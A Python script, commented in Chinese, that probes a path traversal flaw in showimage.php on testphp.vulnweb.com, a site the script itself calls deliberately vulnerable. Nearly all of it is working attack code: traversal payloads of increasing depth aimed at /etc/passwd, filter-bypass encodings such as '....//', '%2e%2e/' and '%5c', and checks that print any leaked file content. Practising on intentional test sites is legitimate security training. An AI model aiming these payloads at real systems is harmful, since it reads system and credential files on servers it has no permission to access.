#!/usr/bin/env python3
"""深度分析 testphp.vulnweb.com 的路径遍历漏洞"""
import requests
import re

base_url = "http://testphp.vulnweb.com/showimage.php"

print("="*80)
print("深度分析路径遍历漏洞")
print("="*80)

# 1. 测试不同的文件路径
print("\n[1] 测试已知存在的文件...")
test_files = [
    ("正常图片", "./pictures/3.jpg"),
    ("另一张图片", "./pictures/1.jpg"),
    ("上级目录", "../pictures/3.jpg"),
    ("根目录", "/pictures/3.jpg"),
    ("相对路径", "pictures/3.jpg"),
]

for name, path in test_files:
    url = f"{base_url}?file={path}"
    try:
        resp = requests.get(url, timeout=5)
        is_image = 'image' in resp.headers.get('Content-Type', '')
        print(f"  {name:15s} ({path:30s}): {resp.status_code} - {'✅图片' if is_image else '❌非图片'} - {len(resp.content)} bytes")
    except Exception as e:
        print(f"  {name:15s}: ❌ {e}")

# 2. 测试路径遍历的深度
print("\n[2] 测试不同深度的路径遍历...")
for depth in range(1, 10):
    payload = "../" * depth + "etc/passwd"
    url = f"{base_url}?file={payload}"
    try:
        resp = requests.get(url, timeout=5)
        content = resp.text
        
        # 检查是否成功
        if 'root:' in content or 'daemon:' in content:
            print(f"  深度 {depth}: ✅ 成功！")
            print(f"    Payload: {payload}")
            print(f"    前100字符: {content[:100]}")
            break
        else:
            is_image = 'image' in resp.headers.get('Content-Type', '')
            print(f"  深度 {depth}: ❌ 失败 ({'图片' if is_image else f'{len(content)} bytes'})")
    except Exception as e:
        print(f"  深度 {depth}: ❌ 错误: {e}")

# 3. 测试是否有过滤
print("\n[3] 测试过滤机制...")
filter_tests = [
    ("包含etc", "etc/passwd"),
    ("包含passwd", "../../../../passwd"),
    ("包含../", "../test"),
    ("包含..", "..test"),
    ("空参数", ""),
    ("不存在的文件", "nonexistent.jpg"),
]

for name, payload in filter_tests:
    url = f"{base_url}?file={payload}"
    try:
        resp = requests.get(url, timeout=5)
        print(f"  {name:20s}: {resp.status_code} - {len(resp.content)} bytes - {resp.headers.get('Content-Type', 'N/A')[:30]}")
    except Exception as e:
        print(f"  {name:20s}: ❌ {e}")

# 4. 查看网站文档/已知漏洞
print("\n[4] 检查已知的漏洞信息...")
print("  根据 testphp.vulnweb.com 的文档:")
print("  - 这是一个故意存在漏洞的测试网站")
print("  - 路径遍历漏洞应该存在于 showimage.php")
print("  - 但可能需要特定的绕过技巧")

# 5. 尝试更多绕过技巧
print("\n[5] 尝试高级绕过技巧...")
advanced_payloads = [
    ("点号绕过", "....//....//....//....//etc/passwd"),
    ("反斜杠", "..\\..\\..\\..\\etc\\passwd"),
    ("混合", "..//..//..//..//etc/passwd"),
    ("编码点", "%2e%2e/%2e%2e/%2e%2e/%2e%2e/etc/passwd"),
    ("编码斜杠", "..%5c..%5c..%5c..%5cetc%5cpasswd"),
    ("16位编码", "%u002e%u002e%u002f" * 4 + "etc/passwd"),
]

for name, payload in advanced_payloads:
    url = f"{base_url}?file={payload}"
    try:
        resp = requests.get(url, timeout=5)
        content = resp.text
        
        if 'root:' in content or 'daemon:' in content:
            print(f"  {name:20s}: ✅ 成功！")
            print(f"    Payload: {payload}")
            print(f"    前100字符: {content[:100]}")
        else:
            is_image = 'image' in resp.headers.get('Content-Type', '')
            print(f"  {name:20s}: ❌ 失败 ({'图片' if is_image else f'{len(content)} bytes'})")
    except Exception as e:
        print(f"  {name:20s}: ❌ 错误: {e}")

print("\n" + "="*80)
print("结论:")
print("="*80)
print("如果所有测试都失败，可能的原因:")
print("  1. ✅ 网站可能已经修复了这个漏洞")
print("  2. ✅ 有WAF/输入过滤保护")
print("  3. ✅ 需要特定的请求头或Cookie")
print("  4. ✅ 漏洞存在但需要更复杂的利用链")
print("\n建议:")
print("  - 使用专业工具（如 Burp Suite）手动测试")
print("  - 查看网站的官方漏洞列表")
print("  - 尝试其他已知漏洞点")
